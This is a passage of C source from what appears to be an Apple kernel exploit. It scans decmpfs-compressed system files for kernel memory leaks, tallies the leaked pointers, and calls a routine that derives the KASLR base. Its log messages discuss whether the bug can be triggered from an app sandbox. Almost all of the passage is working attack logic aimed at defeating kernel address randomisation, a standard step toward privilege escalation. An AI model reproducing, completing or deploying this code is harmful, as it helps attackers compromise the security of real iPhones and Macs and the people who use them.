            "/System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64e.map",
        };
        for (int i = 0; i < (int)(sizeof(known_compressed) / sizeof(known_compressed[0])); i++) {
            if (result->leak_count >= DECMPFS_MAX_LEAKS) break;
            if (is_compressed(known_compressed[i])) {
                kaslr_decmpfs_probe_file(known_compressed[i], result);
            }
        }
    }

    result->scan_complete = true;

    DLOG(result, "--- SCAN COMPLETE ---");
    DLOG(result, "files_scanned=%d compressed=%d readable=%d",
         result->files_scanned, result->compressed_found,
         result->readable_compressed);
    DLOG(result, "total_leaks=%d volatile=%d stable=%d best_file=%s (%d leaks)",
         result->leak_count, result->volatile_count,
         result->leak_count - result->volatile_count,
         result->best_file[0] ? result->best_file : "(none)",
         result->best_file_leaks);

    if (result->leak_count > 0) {
        DLOG(result, "attempting KASLR derivation...");
        kaslr_decmpfs_derive_base(result);
    } else {
        DLOG(result, "NO LEAKS FOUND — possible causes:");
        DLOG(result, "  1. No compressed files accessible from sandbox");
        DLOG(result, "  2. Kernel heap was clean (retry after more activity)");
        DLOG(result, "  3. Bug not triggerable from app sandbox on this build");
    }

    DLOG(result, "=== decmpfs probe complete ===");
}
